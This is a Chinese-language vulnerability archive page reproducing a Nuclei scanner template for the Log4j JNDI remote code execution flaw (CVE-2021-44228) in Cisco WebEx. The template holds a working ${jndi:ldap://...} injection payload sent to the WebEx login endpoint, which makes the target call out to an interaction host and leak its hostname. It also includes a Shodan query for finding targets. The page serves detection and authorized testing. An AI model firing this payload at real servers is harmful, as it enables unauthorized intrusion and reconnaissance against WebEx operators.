---
title: 'cisco-webex-log4j-rce: Cisco WebEx - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: cisco
product: Cisco WebEx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-webex-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/-p-Yv7Y9udg8ks20N9hws9VINmIyf1uXecqPdc20J0i0VQuNpXhsleWNxdHdPn1ksZr18K6n9mgt1deoXZKJBcW7O0kqihOhuWO4ApvRfFxuv1EFEylxQj1kQNxg
references:
- https://s4e.io/tools/cisco-webex-log4j-remote-code-execution-vulnerability-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/cisco-webex-remote-code-execution-apache-log4j_22822
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-webex-log4j-rce.yaml
- https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://blog.talosintelligence.com/apache-log4j-rce-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

# cisco-webex-log4j-rce: Cisco WebEx - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-p-Yv7Y9udg8ks20N9hws9VINmIyf1uXecqPdc20J0i0VQuNpXhsleWNxdHdPn1ksZr18K6n9mgt1deoXZKJBcW7O0kqihOhuWO4ApvRfFxuv1EFEylxQj1kQNxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cisco WebEx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cisco WebEx is susceptible to Log4j JNDI remote code execution. Cisco WebEx provides web conferencing, videoconferencing and contact center as a service applications.

## PoC

```yaml
id: cisco-webex-log4j-rce

info:
  name: Cisco WebEx - Remote Code Execution (Apache Log4j)
  author: shaikhyaser
  severity: critical
  description: |
    Cisco WebEx is susceptible to Log4j JNDI remote code execution. Cisco WebEx provides web conferencing, videoconferencing and contact center as a service applications.
  reference:
    - https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:cisco:webex_meetings_online:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"Cisco WebEx"
    product: webex_meetings_online
    vendor: cisco
  tags: cve,cve2021,rce,jndi,log4j,cisco,webex,oast,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'
  str: "{{rand_base(5)}}"

http:
  - raw:
      - |
        POST /orion/login?siteurl=meet HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/orion/login?siteurl=meet&rnd=0.1359184728177283
        X-Requested-With: XMLHttpRequest
        Content-Type: application/x-www-form-urlencoded

        type=getFailureTimes&username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/{{str}}}&bAjax=true

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output

    extractors:
      - type: kval
        kval:
          - interactsh_ip # Print remote interaction IP in output

      - type: regex
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print injection point in output
        part: interactsh_request

      - type: regex
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+' # Print extracted ${:-{{rand1}}}${:-{{rand2}}}.${hostName} in output
        part: interactsh_request
# digest: 4b0a00483046022100f69e28b827cefc3de170aaa1b09804bfd0f24f4755faeaa4f9b97f0a263d2ea50221009be4d3f851e6b7f209dcb4ca8d783c6c0f5593b4d33a70c6efcf9681cf5a2107:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cisco-webex-log4j-rce-cisco-webex-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_cisco-webex-log4j-rce-cisco-webex-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://s4e.io/tools/cisco-webex-log4j-remote-code-execution-vulnerability-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/cisco-webex-remote-code-execution-apache-log4j_22822
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cisco/cisco-webex-log4j-rce.yaml
- https://tools.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-apache-log4j-qRuKNEbd
- https://blog.talosintelligence.com/apache-log4j-rce-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
